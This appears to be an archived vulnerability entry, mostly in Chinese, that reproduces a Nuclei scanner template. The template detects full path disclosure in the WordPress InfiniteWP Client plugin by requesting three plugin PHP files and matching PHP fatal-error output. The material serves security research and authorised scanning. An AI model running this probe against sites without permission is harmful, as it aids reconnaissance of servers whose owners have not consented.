---
title: 'wp-iwp-client-fpd: WordPress Plugin InfiniteWP Client - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress Plugin InfiniteWP Client
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-iwp-client-fpd.yaml
biupoc_url: https://poc.biu.life/ti/nTURSfkfkfVn8V8EUgBxqjjn_DtoV-xWrT717izkAoC_kNS635oLnYnRsUMpArqQsnbLDGyr9fXSK_om_hsbXI_AkrvvxTf0SlRHIhXdWQJkoo_NkLmvvqMpRfijMqFC
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-infinitewp-client-full-path-disclosure_28404
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-iwp-client-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-infinitewp-client-full-path-disclosure-scanner
- https://wpscan.com/vulnerability/69a32c9f-9771-4af9-933b-6c77ba902cd6/
- https://wordpress.org/plugins/iwp-client/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/iwp-client/infinitewp-client-1130-unauthenticated-limited-directory-traversal-to-arbitrary-txt-file-reading
- https://github.com/advisories/GHSA-4xwv-9wqw-54g9
---

# wp-iwp-client-fpd: WordPress Plugin InfiniteWP Client - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nTURSfkfkfVn8V8EUgBxqjjn_DtoV-xWrT717izkAoC_kNS635oLnYnRsUMpArqQsnbLDGyr9fXSK_om_hsbXI_AkrvvxTf0SlRHIhXdWQJkoo_NkLmvvqMpRfijMqFC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin InfiniteWP Client
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress InfiniteWP Client plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wp-iwp-client-fpd

info:
  name: WordPress Plugin InfiniteWP Client - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress InfiniteWP Client plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/iwp-client/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: iwp-client
    framework: wordpress
    fofa-query: body="/wp-content/plugins/iwp-client/"
  tags: wp,wordpress,wp-plugin,fpd,iwp-client,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/iwp-client/lib/IWPClass.php"
      - "{{BaseURL}}/wp-content/plugins/iwp-client/backup/backup.class.php"
      - "{{BaseURL}}/wp-content/plugins/iwp-client/lib/phpseclib/Crypt/AES.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "iwp-client"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100844a5b313f95f2f57b5638d1cd2d88b3ddea939884e668688d6a933d958006b102205dccc2b2e63426104387be51a5d007ee92115403b9a145f4dfb1e4c71efee7f6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-iwp-client-fpd-wordpress-plugin-infinitewp-client-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-iwp-client-fpd-wordpress-plugin-infinitewp-client-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-iwp-client-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-infinitewp-client-full-path-disclosure_28404
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-iwp-client-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-infinitewp-client-full-path-disclosure-scanner
- https://wpscan.com/vulnerability/69a32c9f-9771-4af9-933b-6c77ba902cd6/
- https://wordpress.org/plugins/iwp-client/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/iwp-client/infinitewp-client-1130-unauthenticated-limited-directory-traversal-to-arbitrary-txt-file-reading
- https://github.com/advisories/GHSA-4xwv-9wqw-54g9
